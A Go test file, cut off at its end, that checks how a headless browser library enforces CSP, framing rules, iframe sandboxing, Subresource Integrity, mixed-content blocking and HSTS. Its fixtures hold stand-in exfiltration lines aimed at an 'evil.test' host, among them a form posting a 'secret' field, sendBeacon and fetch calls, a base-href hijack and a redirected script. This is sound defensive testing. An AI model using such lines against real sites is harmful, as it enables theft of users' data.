package browser

import (
	"context"
	"errors"
	"net/http"
	"net/url"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"
)

// policySite serves pages by their URL without the scheme; the others are
// not found. A page is its headers, one a line, an empty line and its body.
type policySite struct {
	mu    sync.Mutex
	pages map[string]string
	asked []string
	sent  []string // the bodies of POST requests
	heard func(*http.Request)
}

func (s *policySite) RoundTrip(r *http.Request) (*http.Response, error) {
	u := *r.URL
	u.Fragment = ""
	s.mu.Lock()
	if s.heard != nil {
		s.heard(r)
	}
	s.asked = append(s.asked, u.String())
	page, ok := s.pages[u.Host+u.RequestURI()]
	if r.Method == http.MethodPost && r.Body != nil {
		var sb strings.Builder
		buf := make([]byte, 1<<16)
		for n, err := 0, error(nil); err == nil; sb.Write(buf[:n]) {
			n, err = r.Body.Read(buf)
		}
		s.sent = append(s.sent, sb.String())
	}
	s.mu.Unlock()
	if !ok {
		return siteResponse(r, 404, "text/plain", []byte("not found")), nil
	}
	head, body, _ := strings.Cut(page, "\n\n")
	typ, status := "text/html", 200
	switch {
	case strings.HasSuffix(u.Path, ".js"):
		typ = "text/javascript"
	case strings.HasSuffix(u.Path, ".css"):
		typ = "text/css"
	}
	var headers []string
	for _, l := range strings.Split(head, "\n") {
		k, v, ok := strings.Cut(l, ": ")
		if !ok {
			continue
		}
		if k == "Location" {
			status = 302
		}
		if k == "Content-Type" {
			typ = v
			continue
		}
		headers = append(headers, k, v)
	}
	return siteResponse(r, status, typ, []byte(body), headers...), nil
}

func (s *policySite) saw(u string) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	return slices.Contains(s.asked, u)
}

// policyPage opens a page of the site, once it is loaded and idle. console
// returns what the browser refused so far.
func policyPage(t *testing.T, s *policySite, o Options, start string) (p *Page, console func() string) {
	t.Helper()
	o.Transport = s
	b := New(o)
	t.Cleanup(b.Close)
	p = b.NewPage()
	var mu sync.Mutex
	var said []string
	p.Subscribe(func(e Event) {
		if m, ok := e.(ConsoleEvent); ok {
			mu.Lock()
			said = append(said, m.Text)
			mu.Unlock()
		}
	})
	policyLoad(t, p, start)
	return p, func() string {
		mu.Lock()
		defer mu.Unlock()
		return strings.Join(said, "\n")
	}
}

func policyLoad(t *testing.T, p *Page, u string) {
	t.Helper()
	ctx, cancel := context.WithTimeout(t.Context(), 10*time.Second)
	defer cancel()
	if err := p.Navigate(ctx, u); err != nil {
		t.Fatal(err)
	}
	if err := p.WaitIdle(ctx, 30*time.Millisecond); err != nil {
		t.Fatal(err)
	}
}

// evalWait awaits the promise that src gives.
func evalWait(t *testing.T, p *Page, src string) string {
	t.Helper()
	eval(t, p, `window.__r = undefined; Promise.resolve(`+src+`).then(v => window.__r = String(v), e => window.__r = e.name + ': ' + e.message); 0`)
	for range 500 {
		if r := eval(t, p, `String(window.__r)`); r != "undefined" {
			return r
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatalf("%s did not settle", src)
	return ""
}

func expect(t *testing.T, p *Page, src, want string) {
	t.Helper()
	if got := eval(t, p, src); got != want {
		t.Errorf("%s = %q, want %q", src, got, want)
	}
}

func TestCSPScripts(t *testing.T) {
	const run = "window.ran = (window.ran || '') + "
	s := &policySite{pages: map[string]string{
		"a.test/a.js":     "\n\n" + run + "'self '",
		"a.test/n.js":     "\n\n" + run + "'nonce '; const s = document.createElement('script'); s.src = 'https://cdn.test/dyn.js'; document.head.append(s)",
		"a.test/go.js":    "Location: https://evil.test/x.js\n\n",
		"cdn.test/ok.js":  "\n\n" + run + "'cdn '",
		"cdn.test/dyn.js": "\n\n" + run + "'dyn '",
		"evil.test/x.js":  "\n\n" + run + "'EVIL '",
		"a.test/m.js":     "\n\nimport 'https://cdn.test/dep.js'; " + run + "'module '",
		"cdn.test/dep.js": "Access-Control-Allow-Origin: *\n\n" + run + "'dep '",
		"a.test/list": `Content-Security-Policy: script-src 'self' https://cdn.test/ok.js

<body onload="window.ran += 'HANDLER '"><script>window.ran = 'INLINE '</script><script src=/a.js></script><script src=https://cdn.test/ok.js></script>
<script src=https://evil.test/x.js onerror="1"></script><script src=/go.js></script><a id=a href="javascript:window.ran += 'URL '">x</a>`,
		"a.test/nonce": `Content-Security-Policy: script-src 'nonce-abc'

<script nonce=abc>window.ran = 'inline '</script><script nonce=abd>window.ran += 'INLINE '</script><script>window.ran += 'INLINE '</script>
<script nonce=abc src=/n.js></script><script src=/a.js></script>`,
		"a.test/dynamic": `Content-Security-Policy: script-src 'strict-dynamic' 'nonce-abc' https:

<script nonce=abc src=/n.js></script><script src=/a.js></script>`,
		"a.test/module": `Content-Security-Policy: script-src 'nonce-abc'

<script nonce=abc type=module src=/m.js></script><script type=module src=/m.js?2></script>`,
		"a.test/hash": `Content-Security-Policy: script-src 'unsafe-inline' 'sha256-` + hashOf("sha256", []byte("window.ran = 'hash '")) + `'

<script>window.ran = 'hash '</script><script>window.ran = 'OTHER '</script>`,
		"a.test/meta": "\n\n" + `<head><script>window.ran = 'before '</script><meta http-equiv="Content-Security-Policy" content="script-src 'self'"><script>window.ran += 'AFTER '</script><script src=/a.js></script>`,
		"a.test/report": `Content-Security-Policy-Report-Only: script-src 'none'; report-uri /csp

<script>addEventListener('securitypolicyviolation', e => (window.seen ||= []).push(e.disposition + ' ' + e.effectiveDirective + ' ' + e.blockedURI)); window.ran = 'inline '</script><script src=/a.js></script>`,
	}}
	for _, c := range [][2]string{
		{"list", "self cdn "}, {"nonce", "inline nonce "}, {"dynamic", "nonce dyn "}, {"module", "dep module "},
		{"hash", "hash "}, {"meta", "before self "}, {"report", "inline self "},
	} {
		t.Run(c[0], func(t *testing.T) {
			p, console := policyPage(t, s, Options{}, "https://a.test/"+c[0])
			if c[0] == "list" {
				eval(t, p, "document.getElementById('a').click()")
				time.Sleep(50 * time.Millisecond)
			}
			expect(t, p, "window.ran", c[1])
			if c[0] != "report" && !strings.Contains(console(), "violates the following Content Security Policy directive: \"script-src ") {
				t.Errorf("console: %s", console())
			}
		})
	}
	if s.saw("https://evil.test/x.js") {
		t.Error("a script that the policy does not allow was fetched")
	}
	for range 100 {
		if s.mu.Lock(); len(s.sent) > 0 {
			break
		}
		s.mu.Unlock()
		time.Sleep(10 * time.Millisecond)
	}
	if len(s.sent) == 0 || !strings.Contains(s.sent[0], `"violated-directive":"script-src-elem"`) {
		t.Errorf("report: %q", s.sent)
	}
	s.mu.Unlock()
}

func TestCSPEval(t *testing.T) {
	const page = `<script>window.out = []; const t = f => { try { return String(f()) } catch (e) { return e.name } };
out.push(t(() => eval('1+1')), t(() => new Function('return 3')()), t(() => (0, eval)({a: 1}).a), t(() => setTimeout('window.ran = 1', 0)));
WebAssembly.compile(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])).then(() => out.push('wasm'), e => out.push(e.name));</script>`
	s := &policySite{pages: map[string]string{
		"a.test/no":   "Content-Security-Policy: script-src 'unsafe-inline'\n\n" + page,
		"a.test/wasm": "Content-Security-Policy: script-src 'unsafe-inline' 'wasm-unsafe-eval'\n\n" + page,
		"a.test/yes":  "Content-Security-Policy: script-src 'unsafe-inline' 'unsafe-eval'\n\n" + page,
		"a.test/free": "\n\n" + page,
	}}
	for path, want := range map[string]string{
		"no": "EvalError,EvalError,1,0,CompileError,undefined", "wasm": "EvalError,EvalError,1,0,wasm,undefined",
		"yes": "2,3,1,ID,wasm,1", "free": "2,3,1,ID,wasm,1",
	} {
		p, _ := policyPage(t, s, Options{}, "https://a.test/"+path)
		evalWait(t, p, "new Promise(r => setTimeout(r, 50, 'later'))")
		got := eval(t, p, "out[3] = +out[3] ? 'ID' : out[3]; out.concat(String(window.ran)).join()")
		if got != want {
			t.Errorf("%s: %s, want %s", path, got, want)
		}
		// an automation client may use eval all the same
		expect(t, p, "eval('6*7')", "42")
	}
}

func TestCSPStyles(t *testing.T) {
	const page = `<!doctype html><style>#a { width: 11px }</style><style nonce=abc>#b { width: 12px }</style>
<link rel=stylesheet href=/s.css><link rel=stylesheet href=https://evil.test/s.css>
<div id=a style="height: 21px"></div><div id=b></div><div id=c></div><div id=d></div>
<script nonce=abc>const c = document.getElementById('c'), d = document.getElementById('d');
c.style.height = '22px'; d.setAttribute('style', 'height: 23px');
window.w = () => ['a', 'b', 'c', 'd'].map(i => { const s = getComputedStyle(document.getElementById(i)); return s.width.slice(0, 4) + '/' + s.height }).join(' ')</script>`
	s := &policySite{pages: map[string]string{
		"a.test/s.css":    "\n\n#c { width: 13px }",
		"evil.test/s.css": "\n\n#d { width: 14px }",
		"a.test/strict":   "Content-Security-Policy: style-src 'self' 'nonce-abc'\n\n" + page,
		"a.test/free":     "\n\n" + page,
	}}
	for path, want := range map[string]string{
		"strict": "auto/0px 12px/0px 13px/22px auto/0px",
		"free":   "11px/21px 12px/0px 13px/22px 14px/23px",
	} {
		p, _ := policyPage(t, s, Options{ViewportWidth: 500}, "https://a.test/"+path)
		// (the width of a block without one is the body's)
		got := eval(t, p, "w().replace(/484p\\//g, 'auto/')")
		if got != want {
			t.Errorf("%s: %s, want %s", path, got, want)
		}
	}
}

func TestCSPRequests(t *testing.T) {
	s := &policySite{pages: map[string]string{
		"a.test/": `Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline' 'self'; connect-src https://api.test wss://api.test; frame-src https://f.test; form-action 'self'; base-uri 'none'; img-src 'self'; worker-src 'self'

<base href="https://evil.test/"><iframe id=ok src="https://f.test/f"></iframe><iframe id=no src="https://evil.test/f"></iframe>
<form id=f action="https://evil.test/take" method=post><input name=q value=secret></form>
<script>window.v = []; document.addEventListener('securitypolicyviolation', e => v.push(e.effectiveDirective + ' ' + e.blockedURI))</script>`,
		"f.test/f":       "\n\nframe",
		"evil.test/f":    "\n\nevil",
		"evil.test/take": "\n\ntaken",
		"a.test/w.js":    "\n\npostMessage('w')",
		"api.test/x":     "Access-Control-Allow-Origin: *\n\nok",
		"api.test/go":    "Location: https://evil.test/x\nAccess-Control-Allow-Origin: *\n\n",
		"evil.test/x":    "Access-Control-Allow-Origin: *\n\nevil",
	}}
	p, console := policyPage(t, s, Options{LoadImages: true}, "https://a.test/")
	for _, c := range [][2]string{
		{`fetch('https://api.test/x').then(r => r.text())`, "ok"},
		{`fetch('https://evil.test/x')`, "TypeError: Failed to fetch"},
		{`fetch('https://api.test/go')`, "TypeError: Failed to fetch"},
		{`new Promise(r => { const x = new XMLHttpRequest; x.open('GET', 'https://evil.test/x'); x.onerror = () => r('error'); x.onload = () => r('LOAD'); x.send() })`, "error"},
		{`new Promise(r => { const w = new WebSocket('wss://evil.test/ws'); w.onerror = () => r('error'); w.onopen = () => r('OPEN') })`, "error"},
		{`new Promise(r => { const i = new Image; i.onerror = () => r('error'); i.onload = () => r('LOAD'); i.src = 'https://evil.test/i.png' })`, "error"},
		{`new Promise(r => { const w = new Worker('/w.js'); w.onmessage = e => r(e.data); w.onerror = () => r('ERROR') })`, "w"},
		{`new Promise(r => { const w = new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); w.onmessage = e => r('RAN'); w.onerror = () => r('error') })`, "error"},
		{`document.baseURI`, "https://a.test/"},
	} {
		if got := evalWait(t, p, c[0]); got != c[1] {
			t.Errorf("%s: %s, want %s", c[0], got, c[1])
		}
	}
	eval(t, p, `navigator.sendBeacon('https://evil.test/beacon', 'x'); document.getElementById('f').submit()`)
	time.Sleep(100 * time.Millisecond)
	if u := p.URL(); u != "https://a.test/" {
		t.Error("the form went to", u)
	}
	s.mu.Lock()
	for _, u := range s.asked {
		if strings.Contains(u, "evil.test") {
			t.Error("asked", u)
		}
	}
	s.mu.Unlock()
	if !s.saw("https://f.test/f") {
		t.Error("an allowed frame did not load")
	}
	got := eval(t, p, "v.join('\\n')")
	for _, want := range []string{"base-uri https://evil.test/", "frame-src https://evil.test/f", "connect-src https://evil.test/x",
		"connect-src https://api.test/go", "connect-src wss://evil.test/ws", "img-src https://evil.test/i.png", "worker-src blob",
		"connect-src https://evil.test/beacon", "form-action https://evil.test/take"} {
		if !strings.Contains(got, want) {
			t.Errorf("no violation %q in\n%s", want, got)
		}
	}
	if !strings.Contains(console(), "Refused to frame 'https://evil.test/f' because it violates the following Content Security Policy directive: \"frame-src https://f.test\".") {
		t.Error(console())
	}
	// the policy goes with the document: about:blank frames have it too,
	// the next page does not, and an automation client can turn it off
	expect(t, p, `const n = document.createElement('iframe'); document.body.append(n); n.contentWindow.fetch('https://evil.test/x').catch(() => 0); n.contentDocument.querySelectorAll('*').length > 0`, "true")
	if s.saw("https://evil.test/x") {
		t.Error("an about:blank frame escaped the policy")
	}
	p.SetBypassCSP(true)
	if got := evalWait(t, p, `fetch('https://evil.test/x').then(r => r.text())`); got != "evil" {
		t.Error("with the policy bypassed:", got)
	}
}

func TestFraming(t *testing.T) {
	s := &policySite{pages: map[string]string{
		"a.test/deny":    "X-Frame-Options: DENY\n\nsecret",
		"a.test/same":    "X-Frame-Options: SAMEORIGIN\n\nsecret",
		"b.test/same":    "X-Frame-Options: SameOrigin\n\nsecret",
		"b.test/none":    "Content-Security-Policy: frame-ancestors 'none'\n\nsecret",
		"b.test/for-a":   "Content-Security-Policy: frame-ancestors https://a.test\nX-Frame-Options: DENY\n\nsecret",
		"b.test/for-c":   "Content-Security-Policy: frame-ancestors https://c.test\n\nsecret",
		"b.test/nested":  "\n\n<iframe src=https://a.test/same></iframe>",
		"b.test/invalid": "X-Frame-Options: ALLOW-FROM https://c.test\n\nsecret",
	}}
	for u, shown := range map[string]bool{"a.test/deny": false, "a.test/same": true, "b.test/same": false, "b.test/none": false,
		"b.test/for-a": true, "b.test/for-c": false, "b.test/invalid": true, "b.test/nested": false} {
		s.pages["a.test/"] = "\n\n<iframe src='https://" + u + "' onload='window.loads = (window.loads || 0) + 1'></iframe>"
		p, console := policyPage(t, s, Options{}, "https://a.test/")
		var text strings.Builder
		_ = p.Do(func(c *Context) {
			var walk func(c *Context)
			walk = func(c *Context) {
				text.WriteString(textContent(c.doc))
				for _, f := range c.childFrames() {
					walk(f.ctx)
				}
			}
			walk(c)
		})
		if got := strings.Contains(text.String(), "secret"); got != shown {
			t.Errorf("%s shown: %v (%s)", u, got, console())
		}
		expect(t, p, "window.loads", "1")
	}
	// a page of its own is no frame
	p, _ := policyPage(t, s, Options{}, "https://a.test/deny")
	expect(t, p, "document.body.innerText", "secret")
}

func TestSandbox(t *testing.T) {
	const frame = `<script>
const t = f => { try { return String(f()) } catch (e) { return e.name } };
parent.postMessage('ran ' + origin + ' ' + t(() => localStorage.length) + ' ' + t(() => confirm('?')) + ' ' + t(() => !!open('https://b.test/pop')), '*');
</script><form id=f action=https://b.test/form></form><script>f.submit(); top.location = 'https://b.test/top'</script>`
	s := &policySite{pages: map[string]string{"b.test/f": "\n\n" + frame, "b.test/form?": "\n\nform", "b.test/top": "\n\ntop", "b.test/pop": "\n\npop",
		"b.test/csp": "Content-Security-Policy: sandbox allow-scripts\n\n" + frame}}
	for _, c := range []struct{ attr, src, want, asked string }{
		{"sandbox", "f", "", ""},
		{"sandbox=allow-same-origin", "f", "", ""},
		{"sandbox=allow-scripts", "f", "ran null SecurityError false false", ""},
		{"", "csp", "ran null SecurityError false false", ""},
		{"sandbox='allow-scripts allow-same-origin allow-modals'", "f", "ran https://b.test 0 true false", ""},
		{"sandbox='allow-scripts allow-forms'", "f", "ran null SecurityError false false", "https://b.test/form?"},
		{"sandbox='allow-scripts allow-popups'", "f", "ran null SecurityError false true", "https://b.test/pop"},
		{"sandbox='allow-scripts allow-top-navigation'", "f", "ran null SecurityError false false", "https://b.test/top"},
	} {
		t.Run(c.attr+c.src, func(t *testing.T) {
			s.mu.Lock()
			s.asked = nil
			s.pages["a.test/"] = "\n\n<script>onmessage = e => window.got = e.data</script><iframe " + c.attr + " src=https://b.test/" + c.src + "></iframe>"
			s.mu.Unlock()
			p, console := policyPage(t, s, Options{}, "https://a.test/")
			if c.asked != "https://b.test/top" {
				expect(t, p, "window.got || ''", c.want)
			}
			for _, u := range []string{"https://b.test/form?", "https://b.test/form", "https://b.test/pop", "https://b.test/top"} {
				if got := s.saw(u); got != (u == c.asked) {
					t.Errorf("asked %s: %v", u, got)
				}
			}
			if !strings.Contains(console(), "andboxed") {
				t.Error("console:", console())
			}
		})
	}
	// a parent's handlers stay out of a frame without scripts, and a srcdoc
	// frame in a sandboxed one is sandboxed too
	s.pages["a.test/"] = "\n\n" + `<iframe sandbox="allow-same-origin" srcdoc="<body onload='top.bad = 1'><img src=x onerror='top.bad = 2'><noscript>plain</noscript><iframe srcdoc='<script>top.bad = 3</script>'></iframe>"></iframe>`
	p, _ := policyPage(t, s, Options{LoadImages: true}, "https://a.test/")
	expect(t, p, "String(window.bad) + frames[0].document.querySelector('noscript').children.length + frames[0].document.body.innerText.trim()", "undefined0plain")
}

func TestSubresourceIntegrity(t *testing.T) {
	const js, css = "window.ran = (window.ran || 0) + 1 // é", "body { color: rgb(1, 2, 3) }"
	good, bad := "sha384-"+hashOf("sha384", []byte(js)), "sha384-"+hashOf("sha384", []byte("x"))
	s := &policySite{pages: map[string]string{
		"cdn.test/s.js":   "Access-Control-Allow-Origin: *\n\n" + js,
		"a.test/s.js":     "\n\n" + js,
		"cdn.test/s.css":  "Access-Control-Allow-Origin: *\n\n" + css,
		"cdn.test/no.css": "\n\n" + css,
	}}
	style := "sha256-" + hashOf("sha256", []byte(css))
	for name, c := range map[string]struct{ tag, ran, events string }{
		"good":      {`<script src=/s.js integrity="` + good + `" onload="ev('load')" onerror="ev('error')">`, "1", "load"},
		"bad":       {`<script src=/s.js integrity="` + bad + `" onload="ev('load')" onerror="ev('error')">`, "undefined", "error"},
		"either":    {`<script src=/s.js integrity="` + bad + " " + good + `" onload="ev('load')">`, "1", "load"},
		"weaker":    {`<script src=/s.js integrity="sha256-` + hashOf("sha256", []byte(js)) + " " + bad + `" onerror="ev('error')">`, "undefined", "error"},
		"unknown":   {`<script src=/s.js integrity="md5-x" onload="ev('load')">`, "1", "load"},
		"cors":      {`<script src=https://cdn.test/s.js crossorigin integrity="` + good + `" onload="ev('load')">`, "1", "load"},
		"opaque":    {`<script src=https://cdn.test/s.js integrity="` + good + `" onerror="ev('error')">`, "undefined", "error"},
		"module":    {`<script type=module src=/s.js integrity="` + bad + `" onerror="ev('error')">`, "undefined", "error"},
		"async":     {`<script async src=/s.js integrity="` + bad + `" onerror="ev('error')">`, "undefined", "error"},
		"css":       {`<link rel=stylesheet crossorigin href=https://cdn.test/s.css integrity="` + style + `" onload="ev(getComputedStyle(document.documentElement.appendChild(document.body || document.createElement('body'))).color)"><script>`, "undefined", "rgb(1, 2, 3)"},
		"css bad":   {`<link rel=stylesheet crossorigin href=https://cdn.test/s.css integrity="` + good + `" onerror="ev('error')"><script>`, "undefined", "error"},
		"css other": {`<link rel=stylesheet href=https://cdn.test/no.css integrity="` + style + `" onerror="ev('error')"><script>`, "undefined", "error"},
	} {
		t.Run(name, func(t *testing.T) {
			s := &policySite{pages: map[string]string{"a.test/": "\n\n<script>window.evs = []; ev = x => evs.push(x)</script>" + c.tag + "</script><p>"}}
			for k, v := range map[string]string{"cdn.test/s.js": "", "a.test/s.js": "", "cdn.test/s.css": "", "cdn.test/no.css": ""} {
				s.pages[k] = v + integrityPages(js, css)[k]
			}
			p, console := policyPage(t, s, Options{}, "https://a.test/")
			expect(t, p, "String(window.ran)", c.ran)
			expect(t, p, "evs.join()", c.events)
			if refused := strings.Contains(console(), "integrity"); refused != (c.events == "error") {
				t.Error("console:", console())
			}
		})
	}
	s.pages["a.test/"] = "\n\n"
	p, _ := policyPage(t, s, Options{}, "https://a.test/")
	if got := evalWait(t, p, "fetch('/s.js', {integrity: '"+good+"'}).then(r => r.text()).then(t => t.length)"); got == "" || strings.Contains(got, "Error") {
		t.Error("fetch:", got)
	}
	if got := evalWait(t, p, "fetch('/s.js', {integrity: '"+bad+"'})"); got != "TypeError: Failed to fetch" {
		t.Error("fetch with another hash:", got)
	}
}

func integrityPages(js, css string) map[string]string {
	const cors = "Access-Control-Allow-Origin: *\n\n"
	return map[string]string{"cdn.test/s.js": cors + js, "a.test/s.js": "\n\n" + js, "cdn.test/s.css": cors + css, "cdn.test/no.css": "\n\n" + css}
}

func TestMixedContent(t *testing.T) {
	s := &policySite{pages: map[string]string{
		"a.test/": "\n\n" + `<script src=http://b.test/s.js onerror="window.err = 1"></script><link rel=stylesheet href=http://b.test/s.css>
<iframe src=http://b.test/f></iframe><img src=http://b.test/i.png><a id=a href=http://b.test/f>x</a>`,
		"a.test/up":   "Content-Security-Policy: upgrade-insecure-requests\n\n" + `<script src=http://b.test/s.js></script><iframe src=http://b.test/f></iframe><a id=a href=http://a.test/next>x</a>`,
		"b.test/s.js": "\n\nwindow.ran = 1", "b.test/f": "\n\nframe", "a.test/next": "\n\nnext",
	}}
	p, console := policyPage(t, s, Options{LoadImages: true}, "https://a.test/")
	expect(t, p, "String([window.ran, window.err])", ",1")
	for _, c := range [][2]string{
		{`fetch('http://b.test/x')`, "TypeError: Failed to fetch"},
		{`new Promise(r => { try { new WebSocket('ws://b.test/'); r('MADE') } catch (e) { r(e.name) } })`, "SecurityError"},
	} {
		if got := evalWait(t, p, c[0]); got != c[1] {
			t.Errorf("%s: %s", c[0], got)
		}
	}
	s.mu.Lock()
	for _, u := range s.asked {
		if strings.HasPrefix(u, "http:") {
			t.Error("asked", u)
		}
	}
	s.mu.Unlock()
	if !s.saw("https://b.test/i.png") {
		t.Error("the image was not upgraded")
	}
	if !strings.Contains(console(), "requested an insecure script 'http://b.test/s.js'. This request has been blocked; the content must be served over HTTPS.") {
		t.Error(console())
	}
	// a link leaves for an insecure page all the same
	eval(t, p, "document.getElementById('a').click()")
	waitURL(t, p, "http://b.test/f")

	policyLoad(t, p, "https://a.test/up")
	expect(t, p, "window.ran", "1")
	if !s.saw("https://b.test/s.js") || !s.saw("https://b.test/f") {
		t.Error("upgrade-insecure-requests upgraded nothing")
	}
	eval(t, p, "document.getElementById('a').click()")
	waitURL(t, p, "https://a.test/next")

	// an insecure page may load what it likes
	policyLoad(t, p, "http://a.test/")
	expect(t, p, "String([window.ran, window.err])", "1,")
}

func waitURL(t *testing.T, p *Page, want string) {
	t.Helper()
	for range 300 {
		if p.URL() == want {
			ctx, cancel := context.WithTimeout(t.Context(), 5*time.Second)
			_ = p.WaitIdle(ctx, 30*time.Millisecond)
			cancel()
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Errorf("at %s, want %s", p.URL(), want)
}

func TestHSTS(t *testing.T) {
	s := &policySite{pages: map[string]string{
		"a.test/":     "Strict-Transport-Security: max-age=1000; includeSubDomains\n\n",
		"www.a.test/": "\n\n", "b.test/": "Strict-Transport-Security: max-age=1000\n\n", "www.b.test/": "\n\n",
		"a.test/off": "Strict-Transport-Security: max-age=0\n\n", "c.test/": "Location: http://b.test/\n\n",
	}}
	kept := MemoryCache()
	open := func() (*Page, func()) {
		b := New(Options{Transport: s, Storage: kept})
		return b.NewPage(), b.Close
	}
	at := func(p *Page, u, want string) {
		t.Helper()
		policyLoad(t, p, u)
		if got := p.URL(); got != want {
			t.Errorf("%s: at %s, want %s", u, got, want)
		}
	}
	p, done := open()
	at(p, "http://a.test/", "http://a.test/") // (heard over http, it says nothing)
	at(p, "http://a.test/", "http://a.test/")
	at(p, "https://a.test/", "https://a.test/")
	at(p, "http://a.test/", "https://a.test/")
	at(p, "http://www.a.test/", "https://www.a.test/")
	at(p, "https://b.test/", "https://b.test/")
	at(p, "http://www.b.test/", "http://www.b.test/")
	at(p, "http://c.test/", "https://b.test/")
	done()
	// it is kept with the profile
	p, done = open()
	defer done()
	at(p, "http://a.test/", "https://a.test/")
	at(p, "https://a.test/off", "https://a.test/off")
	at(p, "http://a.test/", "http://a.test/")
}

func TestCSPSourceMatching(t *testing.T) {
	self, _ := url.Parse("https://a.test/page")
	for _, c := range []struct {
		source, u  string
		redirected bool
		want       bool
	}{
		{"'self'", "https://a.test/x", false, true},
		{"'self'", "http://a.test/x", false, false},
		{"'self'", "https://a.test:8443/x", false, false},
		{"'self'", "https://b.test/x", false, false},
		{"'none'", "https://a.test/x", false, false},
		{"*", "https://b.test/x", false, true},
		{"*", "data:text/plain,x", false, false},
		{"*", "blob:https://a.test/1", false, false},
		{"data:", "data:text/plain,x", false, true},
		{"https:", "https://b.test/x", false, true},
		{"https:", "http://b.test/x", false, false},
		{"http:", "https://b.test/x", false, true},
		{"b.test", "https://b.test/x", false, true},
		{"b.test", "https://www.b.test/x", false, false},
		{"*.b.test", "https://www.b.test/x", false, true},
		{"*.b.test", "https://b.test/x", false, false},
		{"b.test:*", "https://b.test:99/x", false, true},
		{"b.test", "https://b.test:99/x", false, false},
		{"https://b.test/dir/", "https://b.test/dir/x", false, true},
		{"https://b.test/dir/", "https://b.test/dirx", false, false},
		{"https://b.test/file", "https://b.test/file", false, true},
		{"https://b.test/file", "https://b.test/file2", false, false},
		{"https://b.test/file", "https://b.test/other", true, true}, // (paths would tell where a redirect goes)
		{"https://b.test", "https://b.test.evil.test/", false, false},
		{"wss://b.test", "wss://b.test/ws", false, true},
		{"https://b.test@evil.test", "https://evil.test/", false, false},
	} {
		u, err := url.Parse(c.u)
		if err != nil {
			t.Fatal(err)
		}
		p := parseCSP([]string{"default-src " + c.source}, self, false)
		if _, got := p[0].allows(cspSubject{directive: "img-src", redirected: c.redirected}, u); got != c.want {
			t.Errorf("%s allows %s: %v", c.source, c.u, got)
		}
	}
	// the first of a directive counts, and two policies must both allow
	p := parseCSP([]string{"IMG-SRC 'none'; img-src *, img-src 'self'"}, self, false)
	if _, ok := p[0].allows(cspSubject{directive: "img-src"}, self); ok || len(p) != 2 {
		t.Error("a repeated directive counted, or a list is not two policies")
	}
}

func TestPolicyErrors(t *testing.T) {
	s := &policySite{pages: map[string]string{"a.test/": "Content-Security-Policy: default-src 'none'\n\n<img src=/i.png>"}}
	b := New(Options{Transport: s, LoadImages: true})
	defer b.Close()
	p := b.NewPage()
	got := make(chan error, 10)
	p.Subscribe(func(e Event) {
		if f, ok := e.(RequestFinishedEvent); ok && f.Err != nil {
			select {
			case got <- f.Err:
			default:
			}
		}
	})
	policyLoad(t, p, "https://a.test/")
	select {
	case err := <-got:
		if !errors.Is(err, errCSP) {
			t.Error(err)
		}
	case <-time.After(5 * time.Second):
		t.Error("no event for a refused request")
	}
}

// TestInheritedPolicy: a document from no server has the policy of the one
// that made it, and keeps it when it is loaded again.
func TestInheritedPolicy(t *testing.T) {
	// Report both checks in one message. An iframe can still be starting
	// when a timer in the parent expires, especially under the race detector.
	const try = `<script>window.ranInline = true</script><script nonce=x>
		fetch('https://b.test/leak').then(() => parent.postMessage('LEAK', '*'),
			() => parent.postMessage(window.ranInline ? 'INLINE' : 'refused', '*'))
	</script>`
	s := &policySite{pages: map[string]string{
		"b.test/leak": "Access-Control-Allow-Origin: *\n\nx",
		"a.test/none": "Content-Security-Policy: frame-src 'none'\n\n<iframe src='data:text/html,x'></iframe><script>window.v = []; addEventListener('securitypolicyviolation', e => v.push(e.blockedURI)); const f = document.createElement('iframe'); f.src = URL.createObjectURL(new Blob(['x'], {type: 'text/html'})); document.documentElement.append(f)</script>",
		"a.test/in":   "Content-Security-Policy: default-src 'none'; script-src 'nonce-x'; frame-src data: blob:\n\n",
		"a.test/meta": "\n\n<head><meta http-equiv=content-security-policy content=\"connect-src 'none'\"></head>",
		"a.test/next": "\n\nnext",
	}}
	p, _ := policyPage(t, s, Options{}, "https://a.test/none")
	expect(t, p, "v.includes('blob')", "true")
	// (what is shown instead is of no origin)
	expect(t, p, "[...document.querySelectorAll('iframe')].map(f => f.contentDocument === null).join()", "true,true")

	p, _ = policyPage(t, s, Options{}, "https://a.test/in")
	for _, set := range []string{"f.srcdoc = html", "f.src = 'data:text/html,' + encodeURIComponent(html)", "f.src = URL.createObjectURL(new Blob([html], {type: 'text/html'}))"} {
		got := evalWait(t, p, `new Promise(r => {
			const html = `+strconv.Quote(try)+`;
			const f = document.createElement('iframe');
			onmessage = e => { onmessage = null; f.remove(); r(e.data) };
			`+set+`;
			document.documentElement.append(f)
		})`)
		if got != "refused" {
			t.Errorf("%s: %s", set, got)
		}
	}

	// a page at a blob: URL, left and shown again
	policyLoad(t, p, "https://a.test/meta")
	const leak = "fetch('https://b.test/leak').then(() => 'LEAK', () => 'refused')"
	made := eval(t, p, "location = URL.createObjectURL(new Blob(['<p>made here'], {type: 'text/html'}))")
	waitURL(t, p, made)
	if !strings.HasPrefix(made, "blob:https://a.test/") {
		t.Fatal("at", made)
	}
	check := func(when string) {
		t.Helper()
		if got := evalWait(t, p, leak); got != "refused" || p.URL() != made {
			t.Errorf("%s: %s at %s", when, got, p.URL())
		}
	}
	check("made")
	again := func(start func(func(string, error))) {
		t.Helper()
		done := make(chan error, 1)
		start(func(_ string, err error) { done <- err })
		select {
		case err := <-done:
			if err != nil {
				t.Error(err)
			}
		case <-time.After(5 * time.Second):
			t.Fatal("not loaded")
		}
	}
	again(p.Reload)
	check("reloaded")
	again(func(done func(string, error)) { p.StartNavigation("https://a.test/next", "", done) })
	p.GoHistory(-1)
	waitURL(t, p, made)
	check("back")
	if s.saw("https://b.test/leak") {
		t.Error("the policy was lost")
	}
}

func TestSandboxText(t *testing.T) {
	for _, tc := range []struct{ attr, want string }{
		{"", "sandbox"},
		{"allow-scripts ALLOW-forms nonsense", "sandbox allow-forms allow-scripts"},
		{"allow-top-navigation", "sandbox allow-top-navigation allow-top-navigation-by-user-activation"},
	} {
		s := Sandbox{parseSandbox(tc.attr)}
		text, err := s.MarshalText()
		var back Sandbox
		if err2 := back.UnmarshalText(text); err != nil || err2 != nil || string(text) != tc.want || back != s {
